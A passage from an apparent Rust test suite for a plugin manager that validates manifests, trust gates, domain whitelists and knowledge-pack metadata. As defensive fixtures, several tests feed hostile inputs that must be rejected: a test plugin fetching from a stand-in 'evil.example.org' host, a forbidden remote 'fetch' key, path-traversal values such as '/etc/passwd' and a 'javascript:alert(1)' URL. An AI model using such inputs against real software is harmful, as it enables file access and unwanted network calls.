        "expected DOMAIN_NOT_ALLOWED, got: {err}"
    );
}

#[test]
fn info_source_check_reports_missing_exports() {
    let tmp = tempfile::TempDir::new().unwrap();
    let plugin_dir = tmp.path().join("missing-exports");
    std::fs::create_dir_all(&plugin_dir).unwrap();

    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"id = "missing-exports"
name = "Missing Exports"
version = "0.1.0"
entry = "index.js"
capabilities = ["info_source"]
nav_dynamic = true

[[info_feeds]]
id = "f1"
name = "Feed 1"
"#,
    )
    .unwrap();
    std::fs::write(plugin_dir.join("index.js"), "module.exports = {};\n").unwrap();

    let report = crate::check_plugin_dir(&plugin_dir);
    assert!(!report.ok);
    let missing_count = report
        .issues
        .iter()
        .filter(|i| i.code == "MISSING_EXPORT")
        .count();
    assert_eq!(missing_count, 2, "issues: {:?}", report.issues);
    // `provides` is reported even when the check fails, so index builders can copy it.
    assert_eq!(
        report.provides,
        vec![crate::InfoProvides::Nav, crate::InfoProvides::Feed]
    );
}

#[test]
fn info_source_provides_derived_from_manifest() {
    let parse = |extra: &str| {
        PluginManifest::from_toml_str(&format!(
            "id = \"p\"\nname = \"P\"\nversion = \"1.0.0\"\ncapabilities = [\"info_source\"]\n{extra}"
        ))
        .unwrap()
        .provides()
    };
    use crate::InfoProvides::{Board, Feed, Nav};
    assert_eq!(
        parse("[[nav_packs]]\nid = \"n\"\nname = \"N\"\nentry = \"nav.toml\"\n"),
        vec![Nav]
    );
    assert_eq!(parse("nav_dynamic = true\n"), vec![Nav]);
    assert_eq!(
        parse("[[declarative_feeds]]\nid = \"d\"\nname = \"D\"\nentry = \"feed.toml\"\n"),
        vec![Feed]
    );
    assert_eq!(
        parse(
            "nav_dynamic = true\n[[board_sources]]\nid = \"b\"\nname = \"B\"\n[[info_feeds]]\nid = \"f\"\nname = \"F\"\n"
        ),
        vec![Nav, Feed, Board]
    );

    // Non-info plugins provide nothing, and the field stays out of serialized index entries.
    let tool = PluginManifest::from_toml_str(
        "id = \"t\"\nname = \"T\"\nversion = \"1.0.0\"\ncapabilities = [\"tool\"]\n",
    )
    .unwrap();
    assert!(tool.provides().is_empty());
    let entry: crate::RepoPluginEntry = serde_json::from_str(
        r#"{"id":"x","name":"X","version":"1","download_url":"https://e.com/x.zip","sha256":"00","provides":["feed","board"]}"#,
    )
    .unwrap();
    assert_eq!(entry.provides, vec![Feed, Board]);
    let legacy: crate::RepoPluginEntry = serde_json::from_str(
        r#"{"id":"x","name":"X","version":"1","download_url":"https://e.com/x.zip","sha256":"00"}"#,
    )
    .unwrap();
    assert!(legacy.provides.is_empty());
    assert!(!serde_json::to_string(&legacy).unwrap().contains("provides"));
}

#[test]
fn info_source_scaffold_plain_and_vite() {
    let tmp = tempfile::TempDir::new().unwrap();

    // Plain scaffold: pure declarative nav pack, zero JS, no trust required, passes check.
    let plain_dir = tmp.path().join("my-info-pack");
    init_plugin_scaffold(&plain_dir, ScaffoldKind::InfoSource).unwrap();
    assert!(plain_dir.join("manifest.toml").is_file());
    assert!(plain_dir.join("nav/starter.toml").is_file());
    assert!(plain_dir.join("README.md").is_file());
    assert!(!plain_dir.join("index.js").exists());

    let manifest = PluginManifest::from_file(&plain_dir.join("manifest.toml")).unwrap();
    assert!(manifest.has_capability(PluginCapability::InfoSource));
    assert!(!manifest.requires_script_entry());
    assert!(!manifest.requires_trust());

    let report = crate::check_plugin_dir(&plain_dir);
    assert!(
        report.ok,
        "plain scaffold check failed: {:?}",
        report.issues
    );

    // Vite scaffold: dynamic TypeScript info_source plugin.
    let vite_dir = tmp.path().join("my-info-vite");
    crate::init_plugin_scaffold_vite(&vite_dir, ScaffoldKind::InfoSource).unwrap();
    assert!(vite_dir.join("manifest.toml").is_file());
    assert!(vite_dir.join("package.json").is_file());
    assert!(vite_dir.join("vite.config.ts").is_file());
    assert!(vite_dir.join("src/index.ts").is_file());

    let vite_manifest = PluginManifest::from_file(&vite_dir.join("manifest.toml")).unwrap();
    assert!(vite_manifest.has_capability(PluginCapability::InfoSource));
    assert!(vite_manifest.requires_script_entry());
    assert!(vite_manifest.requires_trust());
}

#[test]
fn info_source_nav_table_layout_column_labels_and_copy_entries() {
    let tmp = tempfile::TempDir::new().unwrap();
    let plugin_dir = tmp.path().join("nav-table-plugin");
    std::fs::create_dir_all(plugin_dir.join("nav")).unwrap();

    // Valid table layout + column_labels + copy-only + url+copy entries.
    std::fs::write(
        plugin_dir.join("nav/directory.toml"),
        r#"schema_version = 1
name = { zh = "赛事目录", en = "Directory" }

[[categories]]
id = "groups"
name = { zh = "交流群组", en = "Community Groups" }
order = 10
layout = "table"

[categories.column_labels]
copy = { zh = "群号", en = "Group ID" }
meta = { zh = "维护方", en = "Maintainer" }
note = { zh = "说明", en = "Note" }

[[entries]]
id = "copy-only"
category = "groups"
title = "Regional Contest Group"
copy_value = "123456789"
copy_label = { zh = "复制群号", en = "Copy ID" }
meta = { zh = "社区维护", en = "Community" }
note = { zh = "需备注学校", en = "School required" }
detail = { zh = "面向参赛选手的赛前通知群。", en = "Pre-contest announcements." }
tags = ["group"]

[[entries]]
id = "url-and-copy"
category = "groups"
title = "Portal + Code"
url = "https://example.com/portal"
copy_value = "INVITE-2026"
tags = ["portal"]
"#,
    )
    .unwrap();

    let (doc, _) = crate::load_nav_pack_file(&plugin_dir, "nav/directory.toml").unwrap();
    assert_eq!(doc.categories.len(), 1);
    assert_eq!(doc.categories[0].layout.as_deref(), Some("table"));
    let labels = doc.categories[0].column_labels.as_ref().unwrap();
    assert_eq!(labels.copy.as_ref().unwrap().resolve("en"), "Group ID");
    assert_eq!(labels.meta.as_ref().unwrap().resolve("en"), "Maintainer");
    assert_eq!(labels.note.as_ref().unwrap().resolve("en"), "Note");

    assert_eq!(doc.entries.len(), 2);
    assert!(doc.entries[0].url.is_none());
    assert_eq!(doc.entries[0].copy_value.as_deref(), Some("123456789"));
    assert_eq!(
        doc.entries[0].copy_label.as_ref().unwrap().resolve("zh"),
        "复制群号"
    );
    assert_eq!(
        doc.entries[0].detail.as_ref().unwrap().resolve("en"),
        "Pre-contest announcements."
    );
    assert_eq!(
        doc.entries[1].url.as_deref(),
        Some("https://example.com/portal")
    );
    assert_eq!(doc.entries[1].copy_value.as_deref(), Some("INVITE-2026"));

    // Invalid layout rejected.
    std::fs::write(
        plugin_dir.join("nav/bad_layout.toml"),
        r#"schema_version = 1
[[categories]]
id = "c1"
name = "Cat"
layout = "carousel"
"#,
    )
    .unwrap();
    let err = crate::load_nav_pack_file(&plugin_dir, "nav/bad_layout.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");
    assert!(err.to_string().contains("layout"));

    // Entry missing both url and copy_value rejected.
    std::fs::write(
        plugin_dir.join("nav/no_target.toml"),
        r#"schema_version = 1
[[entries]]
id = "empty"
category = "c1"
title = "Nowhere"
"#,
    )
    .unwrap();
    let err = crate::load_nav_pack_file(&plugin_dir, "nav/no_target.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // copy_value > 256 chars rejected.
    std::fs::write(
        plugin_dir.join("nav/long_copy.toml"),
        format!(
            "schema_version = 1\n[[entries]]\nid = \"e\"\ncategory = \"c\"\ntitle = \"T\"\ncopy_value = \"{}\"\n",
            "x".repeat(crate::MAX_NAV_COPY_VALUE_CHARS + 1)
        ),
    )
    .unwrap();
    let err = crate::load_nav_pack_file(&plugin_dir, "nav/long_copy.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // detail > 4096 chars rejected.
    std::fs::write(
        plugin_dir.join("nav/long_detail.toml"),
        format!(
            "schema_version = 1\n[[entries]]\nid = \"e\"\ncategory = \"c\"\ntitle = \"T\"\ncopy_value = \"ok\"\ndetail = \"{}\"\n",
            "d".repeat(crate::MAX_NAV_DETAIL_CHARS + 1)
        ),
    )
    .unwrap();
    let err = crate::load_nav_pack_file(&plugin_dir, "nav/long_detail.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // QuickJS fetchInfoNav also enforces layout and url/copy_value validation.
    let manifest = PluginManifest::from_toml_str(
        r#"id = "dyn-nav-check"
name = "Dyn Nav Check"
version = "0.1.0"
entry = "index.js"
capabilities = ["info_source"]
nav_dynamic = true
"#,
    )
    .unwrap();
    let host_ctx = HostContext {
        manifest,
        http_client: Arc::new(MockHttpClient::new(|_| unreachable!())),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };

    let valid_js = r#"
function fetchInfoNav() {
  return {
    categories: [{ id: "t", name: "Table", layout: "table", column_labels: { copy: "Code" } }],
    entries: [{ id: "e1", category: "t", title: "Copy Item", copy_value: "ABC-123" }]
  };
}
module.exports = { fetchInfoNav };
"#;
    let client = crate::InfoPluginClient::new(valid_js, &host_ctx);
    let res = client.fetch_info_nav().unwrap();
    assert_eq!(res.categories[0].layout.as_deref(), Some("table"));
    assert_eq!(res.entries[0].copy_value.as_deref(), Some("ABC-123"));

    let bad_layout_js = r#"
function fetchInfoNav() {
  return {
    categories: [{ id: "t", name: "Bad", layout: "kanban" }],
    entries: []
  };
}
module.exports = { fetchInfoNav };
"#;
    let err = crate::InfoPluginClient::new(bad_layout_js, &host_ctx)
        .fetch_info_nav()
        .unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    let missing_target_js = r#"
function fetchInfoNav() {
  return {
    categories: [],
    entries: [{ id: "e1", category: "t", title: "Missing Target" }]
  };
}
module.exports = { fetchInfoNav };
"#;
    let err = crate::InfoPluginClient::new(missing_target_js, &host_ctx)
        .fetch_info_nav()
        .unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");
}

#[test]
fn board_sources_manifest_validation_rules() {
    // Valid [[board_sources]] under info_source requires script entry.
    let valid = PluginManifest::from_toml_str(
        r#"id = "board-idx"
name = "Board Index"
version = "1.0.0"
capabilities = ["info_source"]

[permissions]
domains = ["board.example.com"]

[[board_sources]]
id = "rankland"
name = { zh = "RankLand 榜单", en = "RankLand Standings" }

[[board_sources]]
id = "xcpcio"
name = "XCPCIO"
"#,
    )
    .unwrap();
    assert_eq!(valid.board_sources.len(), 2);
    assert_eq!(valid.provides(), vec![crate::InfoProvides::Board]);
    assert!(valid.requires_script_entry());
    assert!(valid.requires_trust());

    // [[board_sources]] without info_source capability fails.
    let missing_cap = PluginManifest::from_toml_str(
        r#"id = "board-no-cap"
name = "Board No Cap"
version = "1.0.0"
capabilities = ["tool"]

[[board_sources]]
id = "rankland"
name = "RankLand"
"#,
    )
    .unwrap_err();
    assert_eq!(missing_cap.code(), "INVALID_MANIFEST");

    // Duplicate board_source id fails.
    let dup_id = PluginManifest::from_toml_str(
        r#"id = "board-dup"
name = "Board Dup"
version = "1.0.0"
capabilities = ["info_source"]

[[board_sources]]
id = "same-id"
name = "First"

[[board_sources]]
id = "same-id"
name = "Second"
"#,
    )
    .unwrap_err();
    assert_eq!(dup_id.code(), "INVALID_MANIFEST");

    // Invalid (empty/uppercase) board_source id fails.
    let bad_id = PluginManifest::from_toml_str(
        r#"id = "board-bad-id"
name = "Board Bad ID"
version = "1.0.0"
capabilities = ["info_source"]

[[board_sources]]
id = "UPPER"
name = "Bad"
"#,
    )
    .unwrap_err();
    assert_eq!(bad_id.code(), "INVALID_MANIFEST");

    // Empty name fails.
    let empty_name = PluginManifest::from_toml_str(
        r#"id = "board-empty-name"
name = "Board Empty Name"
version = "1.0.0"
capabilities = ["info_source"]

[[board_sources]]
id = "rankland"
name = "   "
"#,
    )
    .unwrap_err();
    assert_eq!(empty_name.code(), "INVALID_MANIFEST");
}

#[test]
fn board_sources_quickjs_fetch_index_contest_trust_gate_and_domain_whitelist() {
    let tmp = tempfile::TempDir::new().unwrap();
    let plugin_dir = tmp.path().join("iccpc-board");
    std::fs::create_dir_all(&plugin_dir).unwrap();

    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"id = "iccpc-board"
name = "ICCPC Board"
version = "1.0.0"
entry = "index.js"
capabilities = ["info_source"]

[permissions]
domains = ["board.example.com"]

[[board_sources]]
id = "iccpc-rank"
name = { zh = "ICCPC 外榜", en = "ICCPC Standings" }
"#,
    )
    .unwrap();

    // Missing fetchBoardIndex fails check_plugin_dir.
    std::fs::write(plugin_dir.join("index.js"), "module.exports = {};\n").unwrap();
    let bad_report = crate::check_plugin_dir(&plugin_dir);
    assert!(!bad_report.ok);
    assert!(
        bad_report
            .issues
            .iter()
            .any(|i| i.code == "MISSING_EXPORT" && i.message.contains("fetchBoardIndex"))
    );

    // Provide full fetchBoardIndex & fetchBoardContest implementation.
    std::fs::write(
        plugin_dir.join("index.js"),
        r#"function fetchBoardIndex(ctx) {
  const res = host.http.fetch({
    url: "https://board.example.com/index/" + ctx.boardSourceId + ".json",
  });
  const list = JSON.parse(res.body);
  return {
    contests: list.map((c) => ({
      id: c.id,
      title: c.title,
      year: c.year,
      category: c.category,
      start_time: c.start_time,
      duration_seconds: 18000,
      frozen_seconds: 3600,
      problem_count: c.problem_count,
      protocol: c.protocol,
      data_url: c.data_url,
      url: c.url,
      tags: c.tags || [],
    })),
  };
}

function fetchBoardContest(ctx) {
  if (ctx.contestId === "blocked") {
    host.http.fetch({ url: "https://evil.example.org/board.json" });
  }
  const res = host.http.fetch({
    url: "https://board.example.com/contest/" + ctx.contestId + ".json",
  });
  return JSON.parse(res.body);
}

module.exports = { fetchBoardIndex, fetchBoardContest };
"#,
    )
    .unwrap();

    let report = crate::check_plugin_dir(&plugin_dir);
    assert!(report.ok, "unexpected check issues: {:?}", report.issues);

    let data_dir = tmp.path().join("data");
    let pm = PluginManager::new(&data_dir);
    let installed = pm.link_plugin_dir(&plugin_dir).unwrap();
    // Declares domains permission -> MUST require trust.
    assert!(installed.pending_trust);
    // Untrusted plugins are excluded from list_board_sources().
    assert!(pm.list_board_sources().is_empty());

    let mock_http = Arc::new(MockHttpClient::new(|req| {
        if req.url == "https://board.example.com/index/iccpc-rank.json" {
            return ok_json(
                r#"[
  {
    "id": "ccpc-2025-jinan",
    "title": "2025 CCPC Jinan",
    "year": 2025,
    "category": "ccpc",
    "start_time": 1761440400,
    "problem_count": 13,
    "protocol": "srk",
    "data_url": "https://board.example.com/data/ccpc-2025-jinan.srk.json",
    "url": "https://board.example.com/view/ccpc-2025-jinan",
    "tags": ["ccpc", "2025"]
  }
]"#,
            );
        }
        if req.url == "https://board.example.com/contest/ccpc-2025-jinan.json" {
            return ok_json(
                r#"{
  "meta": {
    "id": "ccpc-2025-jinan",
    "title": "2025 CCPC Jinan",
    "year": 2025,
    "category": "ccpc",
    "start_time": 1761440400,
    "problem_count": 3,
    "problem_labels": ["A", "B", "C"],
    "medals": { "gold": 30, "silver": 60, "bronze": 90 },
    "groups": [{ "id": "official", "name": "正式队" }]
  },
  "teams": [
    {
      "team_id": "t1",
      "name": "Team Alpha",
      "organization": "Example Univ",
      "members": ["Alice", "Bob", "Carol"],
      "groups": ["official"]
    }
  ],
  "runs": [
    {
      "run_id": "r1",
      "team_id": "t1",
      "problem_index": 0,
      "timestamp_seconds": 420,
      "status": "AC"
    }
  ]
}"#,
            );
        }
        panic!("unexpected mock url: {}", req.url);
    }));
    let creds = Arc::new(MemoryCredentialStore::new());

    let idx_ctx = crate::PluginBoardIndexContext {
        board_source_id: "iccpc-rank".to_string(),
    };
    let contest_ctx = crate::PluginBoardContestContext {
        board_source_id: "iccpc-rank".to_string(),
        contest_id: "ccpc-2025-jinan".to_string(),
    };

    // Untrusted plugin is rejected by trust gate.
    assert_eq!(
        pm.fetch_board_index_with_host("iccpc-board", &idx_ctx, mock_http.clone(), creds.clone())
            .unwrap_err()
            .code(),
        "PLUGIN_UNTRUSTED"
    );
    assert_eq!(
        pm.fetch_board_contest_with_host(
            "iccpc-board",
            &contest_ctx,
            mock_http.clone(),
            creds.clone()
        )
        .unwrap_err()
        .code(),
        "PLUGIN_UNTRUSTED"
    );

    // Trust plugin -> list_board_sources and both hooks work.
    pm.trust_plugin("iccpc-board").unwrap();
    let registered = pm.list_board_sources();
    assert_eq!(registered.len(), 1);
    assert_eq!(registered[0].plugin_id, "iccpc-board");
    assert_eq!(registered[0].source.id, "iccpc-rank");

    let index_res = pm
        .fetch_board_index_with_host("iccpc-board", &idx_ctx, mock_http.clone(), creds.clone())
        .unwrap();
    assert_eq!(index_res.contests.len(), 1);
    assert_eq!(index_res.contests[0].id, "ccpc-2025-jinan");
    assert_eq!(index_res.contests[0].protocol.as_deref(), Some("srk"));
    assert_eq!(
        index_res.contests[0].data_url.as_deref(),
        Some("https://board.example.com/data/ccpc-2025-jinan.srk.json")
    );

    let contest_res = pm
        .fetch_board_contest_with_host(
            "iccpc-board",
            &contest_ctx,
            mock_http.clone(),
            creds.clone(),
        )
        .unwrap();
    assert_eq!(contest_res.meta.id, "ccpc-2025-jinan");
    assert_eq!(contest_res.meta.duration_seconds, 18_000);
    assert_eq!(contest_res.meta.frozen_seconds, 3_600);
    assert_eq!(contest_res.meta.penalty_minutes, 20);
    assert_eq!(contest_res.teams.len(), 1);
    assert_eq!(contest_res.runs.len(), 1);
    assert_eq!(contest_res.runs[0].status, "AC");

    // Unknown board_source_id is rejected before entering QuickJS.
    let unknown_ctx = crate::PluginBoardIndexContext {
        board_source_id: "nonexistent".to_string(),
    };
    assert_eq!(
        pm.fetch_board_index_with_host(
            "iccpc-board",
            &unknown_ctx,
            mock_http.clone(),
            creds.clone()
        )
        .unwrap_err()
        .code(),
        "INVALID_ARGUMENT"
    );

    // Domain whitelist enforced inside fetchBoardContest.
    let blocked_ctx = crate::PluginBoardContestContext {
        board_source_id: "iccpc-rank".to_string(),
        contest_id: "blocked".to_string(),
    };
    assert_eq!(
        pm.fetch_board_contest_with_host(
            "iccpc-board",
            &blocked_ctx,
            mock_http.clone(),
            creds.clone()
        )
        .unwrap_err()
        .code(),
        "DOMAIN_NOT_ALLOWED"
    );
}

#[test]
fn board_sources_response_validation_rejects_bad_urls_protocols_and_statuses() {
    let manifest = PluginManifest::from_toml_str(
        r#"id = "board-val"
name = "Board Validation"
version = "1.0.0"
capabilities = ["info_source"]

[[board_sources]]
id = "src"
name = "Source"
"#,
    )
    .unwrap();
    let host_ctx = HostContext {
        manifest,
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };

    let bad_http_js = r#"
function fetchBoardIndex() {
  return {
    contests: [{ id: "c1", title: "C1", protocol: "srk", data_url: "http://example.com/a.srk.json" }]
  };
}
module.exports = { fetchBoardIndex };
"#;
    let err = crate::InfoPluginClient::new(bad_http_js, &host_ctx)
        .fetch_board_index(&crate::PluginBoardIndexContext {
            board_source_id: "src".into(),
        })
        .unwrap_err();
    assert_eq!(err.code(), "HTTP_NOT_ALLOWED");

    let bad_proto_js = r#"
function fetchBoardIndex() {
  return {
    contests: [{ id: "c1", title: "C1", protocol: "unknown" }]
  };
}
module.exports = { fetchBoardIndex };
"#;
    let err = crate::InfoPluginClient::new(bad_proto_js, &host_ctx)
        .fetch_board_index(&crate::PluginBoardIndexContext {
            board_source_id: "src".into(),
        })
        .unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    let bad_status_js = r#"
function fetchBoardContest() {
  return {
    meta: { id: "c1", title: "C1" },
    teams: [{ team_id: "t1", name: "T1" }],
    runs: [{ run_id: "r1", team_id: "t1", problem_index: 0, timestamp_seconds: 10, status: "BOGUS" }]
  };
}
module.exports = { fetchBoardContest };
"#;
    let err = crate::InfoPluginClient::new(bad_status_js, &host_ctx)
        .fetch_board_contest(&crate::PluginBoardContestContext {
            board_source_id: "src".into(),
            contest_id: "c1".into(),
        })
        .unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");
}

#[test]
fn knowledge_pack_manifest_validation_and_trust_exemption() {
    // Serde serialization of PluginCapability::KnowledgePack.
    assert_eq!(
        serde_json::to_string(&PluginCapability::KnowledgePack).unwrap(),
        "\"knowledge_pack\""
    );

    // Valid pure declarative knowledge_pack manifest: no script entry, no trust prompt.
    let valid = PluginManifest::from_toml_str(
        r#"id = "oi-notes"
name = "OI Notes"
version = "1.0.0"
capabilities = ["knowledge_pack"]

[[knowledge_packs]]
id = "algo-notes"
name = { zh = "算法笔记", en = "Algorithm Notes" }
path = "pack"
license = "CC-BY-SA-4.0"
upstream_repo = "https://github.com/example/algo-notes"
"#,
    )
    .unwrap();
    assert!(valid.has_capability(PluginCapability::KnowledgePack));
    assert!(!valid.requires_script_entry());
    assert!(!valid.requires_trust());
    assert_eq!(valid.knowledge_packs.len(), 1);
    assert_eq!(valid.knowledge_packs[0].path, "pack");

    // knowledge_pack capability without [[knowledge_packs]] fails.
    let missing_packs = PluginManifest::from_toml_str(
        r#"id = "kp-empty"
name = "Empty KP"
version = "1.0.0"
capabilities = ["knowledge_pack"]
"#,
    )
    .unwrap_err();
    assert_eq!(missing_packs.code(), "INVALID_MANIFEST");

    // [[knowledge_packs]] without knowledge_pack capability fails.
    let missing_cap = PluginManifest::from_toml_str(
        r#"id = "kp-no-cap"
name = "No Cap"
version = "1.0.0"
capabilities = ["tool"]

[[knowledge_packs]]
id = "notes"
name = "Notes"
path = "pack"
"#,
    )
    .unwrap_err();
    assert_eq!(missing_cap.code(), "INVALID_MANIFEST");

    // Duplicate knowledge_pack id fails.
    let dup_id = PluginManifest::from_toml_str(
        r#"id = "kp-dup"
name = "Dup"
version = "1.0.0"
capabilities = ["knowledge_pack"]

[[knowledge_packs]]
id = "same"
name = "One"
path = "pack1"

[[knowledge_packs]]
id = "same"
name = "Two"
path = "pack2"
"#,
    )
    .unwrap_err();
    assert_eq!(dup_id.code(), "INVALID_MANIFEST");

    // Path traversal (..), absolute path, and backslash are all rejected.
    for bad_path in ["../escape", "/etc/passwd", "pack\\sub"] {
        let err = PluginManifest::from_toml_str(&format!(
            r#"id = "kp-bad-path"
name = "Bad Path"
version = "1.0.0"
capabilities = ["knowledge_pack"]

[[knowledge_packs]]
id = "notes"
name = "Notes"
path = '{bad_path}'
"#
        ))
        .unwrap_err();
        assert_eq!(
            err.code(),
            "INVALID_MANIFEST",
            "expected INVALID_MANIFEST for path '{bad_path}', got {err}"
        );
    }

    // CC BY-NC-SA 4.0 / NonCommercial mixing is strictly rejected.
    // Standalone NonCommercial licenses are permitted in manifest.toml, while empty license fails.
    for valid_nc_license in ["CC-BY-NC-SA-4.0", "NonCommercial-Repost"] {
        assert!(
            PluginManifest::from_toml_str(&format!(
                r#"id = "kp-nc-lic"
name = "NC License"
version = "1.0.0"
capabilities = ["knowledge_pack"]

[[knowledge_packs]]
id = "notes"
name = "Notes"
path = "pack"
license = "{valid_nc_license}"
"#
            ))
            .is_ok()
        );
    }

    let empty_lic_err = PluginManifest::from_toml_str(
        r#"id = "kp-empty-lic"
name = "Empty License"
version = "1.0.0"
capabilities = ["knowledge_pack"]

[[knowledge_packs]]
id = "notes"
name = "Notes"
path = "pack"
license = "   "
"#,
    )
    .unwrap_err();
    assert_eq!(empty_lic_err.code(), "INVALID_MANIFEST");

    // Non-HTTP(S) upstream_repo is rejected.
    let bad_repo = PluginManifest::from_toml_str(
        r#"id = "kp-bad-repo"
name = "Bad Repo"
version = "1.0.0"
capabilities = ["knowledge_pack"]

[[knowledge_packs]]
id = "notes"
name = "Notes"
path = "pack"
upstream_repo = "javascript:alert(1)"
"#,
    )
    .unwrap_err();
    assert_eq!(bad_repo.code(), "INVALID_MANIFEST");
}

#[test]
fn knowledge_pack_toml_tasl_and_compliance_validation() {
    let good_toml = r#"pack_id = "oi-wiki-core"
name = { zh = "OI Wiki 精选", en = "OI Wiki Core" }
version = "0.1.0"
upstream_repo = "https://github.com/OI-wiki/OI-wiki"
license = "CC-BY-SA-4.0"
layout_flavor = "mkdocs"
docs_dir = "docs"
snippets_base_paths = ["docs"]
redirects_file = "redirects.json"
skill_map_file = "skills.toml"
sata_notice = true

[attribution]
title = "OI Wiki"
author = "OI Wiki Contributors"
source = "https://oi-wiki.org/"
license_url = "https://creativecommons.org/licenses/by-sa/4.0/"

[files]
"docs/index.md" = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
"#;
    let meta = crate::validate_pack_toml_str(good_toml).unwrap();
    assert_eq!(meta.pack_id, "oi-wiki-core");
    assert_eq!(meta.layout_flavor, crate::KnowledgePackLayoutFlavor::Mkdocs);
    assert_eq!(
        meta.attribution.as_ref().unwrap().author,
        "OI Wiki Contributors"
    );
    assert_eq!(meta.files.len(), 1);

    // CC BY-SA 4.0 without [attribution] fails.
    let missing_tasl = r#"pack_id = "no-tasl"
name = "No TASL"
version = "0.1.0"
license = "CC-BY-SA-4.0"
"#;
    assert_eq!(
        crate::validate_pack_toml_str(missing_tasl)
            .unwrap_err()
            .code(),
        "INVALID_MANIFEST"
    );

    // Standalone NonCommercial / CC BY-NC-SA pack without attribution fails,
    // while one with complete TASL attribution succeeds.
    let nc_without_attr = r#"pack_id = "nc-missing-attr"
name = "NC Missing Attr"
version = "0.1.0"
license = "CC BY-NC-SA 4.0"
"#;
    assert_eq!(
        crate::validate_pack_toml_str(nc_without_attr)
            .unwrap_err()
            .code(),
        "INVALID_MANIFEST"
    );

    let nc_with_attr = r#"pack_id = "nc-valid"
name = "NC Valid"
version = "0.1.0"
license = "CC-BY-NC-SA-4.0"

[attribution]
title = "Pack"
author = "Author"
source = "https://example.com"
license_url = "https://creativecommons.org/licenses/by-nc-sa/4.0/"
"#;
    assert!(crate::validate_pack_toml_str(nc_with_attr).is_ok());

    // Forbidden script/fetch/template keys are rejected.
    for forbidden_line in [
        "script = \"run.js\"",
        "fetch = \"https://evil.example/pack\"",
        "template_override = \"custom.typ\"",
        "permissions = { workspace_write = true }",
    ] {
        let bad = format!(
            r#"pack_id = "bad-key"
name = "Bad Key"
version = "0.1.0"
license = "MIT"
{forbidden_line}
"#
        );
        assert_eq!(
            crate::validate_pack_toml_str(&bad).unwrap_err().code(),
            "INVALID_MANIFEST",
            "expected rejection for '{forbidden_line}'"
        );
    }

    // Traversal in docs_dir fails.
    let bad_docs_dir = r#"pack_id = "bad-docs"
name = "Bad Docs"
version = "0.1.0"
license = "MIT"
docs_dir = "../outside"
"#;
    assert_eq!(
        crate::validate_pack_toml_str(bad_docs_dir)
            .unwrap_err()
            .code(),
        "ZIP_SLIP"
    );
}

#[test]
fn knowledge_pack_scaffold_check_pack_install_and_load() {
    let tmp = tempfile::TempDir::new().unwrap();
    let plugin_src = tmp.path().join("my-algo-wiki");
    init_plugin_scaffold(&plugin_src, ScaffoldKind::KnowledgePack).unwrap();

    // Pure declarative scaffold: manifest.toml, pack/pack.toml, pack/LICENSE, pack/docs/index.md, no index.js.
    assert!(plugin_src.join("manifest.toml").is_file());
    assert!(plugin_src.join("pack/pack.toml").is_file());
    assert!(plugin_src.join("pack/LICENSE").is_file());
    assert!(plugin_src.join("pack/docs/index.md").is_file());
    assert!(!plugin_src.join("index.js").exists());

    // Vite scaffold delegates to declarative scaffold for KnowledgePack.
    let vite_dir = tmp.path().join("my-algo-wiki-vite");
    crate::init_plugin_scaffold_vite(&vite_dir, ScaffoldKind::KnowledgePack).unwrap();
    assert!(vite_dir.join("pack/pack.toml").is_file());
    assert!(!vite_dir.join("package.json").exists());

    // check_plugin_dir passes with 0 issues.
    let report = crate::check_plugin_dir(&plugin_src);
    assert!(
        report.ok,
        "knowledge_pack scaffold check failed: {:?}",
        report.issues
    );

    // pack_plugin_dir bundles manifest + pack directory files cleanly.
    let zip_out = tmp.path().join("my-algo-wiki.zip");
    let packed = crate::pack_plugin_dir(&plugin_src, Some(&zip_out)).unwrap();
    assert!(packed.files.iter().any(|f| f == "manifest.toml"));
    assert!(packed.files.iter().any(|f| f == "pack/pack.toml"));
    assert!(packed.files.iter().any(|f| f == "pack/LICENSE"));
    assert!(packed.files.iter().any(|f| f == "pack/docs/index.md"));

    // Installing from zip into PluginManager MUST NOT set pending_trust.
    let data_dir = tmp.path().join("data");
    let pm = PluginManager::new(&data_dir);
    let installed = pm.install_from_zip(&zip_out).unwrap();
    assert_eq!(installed.manifest.id, "my-algo-wiki");
    assert!(!installed.pending_trust);
    assert!(!installed.has_network);

    // load_knowledge_packs discovers the pack cleanly.
    let loaded = pm.load_knowledge_packs();
    assert!(loaded.errors.is_empty(), "errors: {:?}", loaded.errors);
    assert_eq!(loaded.packs.len(), 1);
    let kp = &loaded.packs[0];
    assert_eq!(kp.plugin_id, "my-algo-wiki");
    assert_eq!(kp.pack_id, "my-algo-wiki");
    assert_eq!(kp.target_kind, crate::KnowledgePackTargetKind::Directory);
    assert_eq!(kp.license.as_deref(), Some("CC-BY-SA-4.0"));
    assert!(kp.meta.is_some());
    assert!(kp.size_bytes > 0);

    // Removing LICENSE from a CC BY-SA pack fails check_plugin_dir.
    std::fs::remove_file(plugin_src.join("pack/LICENSE")).unwrap();
    let missing_lic = crate::check_plugin_dir(&plugin_src);
    assert!(!missing_lic.ok);
    assert!(
        missing_lic
            .issues
            .iter()
            .any(|i| i.message.contains("LICENSE"))
    );
}

#[test]
fn knowledge_pack_kpack_archive_and_size_guardrail() {
    let tmp = tempfile::TempDir::new().unwrap();
    let plugin_dir = tmp.path().join("kpack-archive-plugin");
    std::fs::create_dir_all(&plugin_dir).unwrap();

    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"id = "kpack-archive-plugin"
name = "Kpack Archive Plugin"
version = "1.0.0"
capabilities = ["knowledge_pack"]

[[knowledge_packs]]
id = "cp-algo"
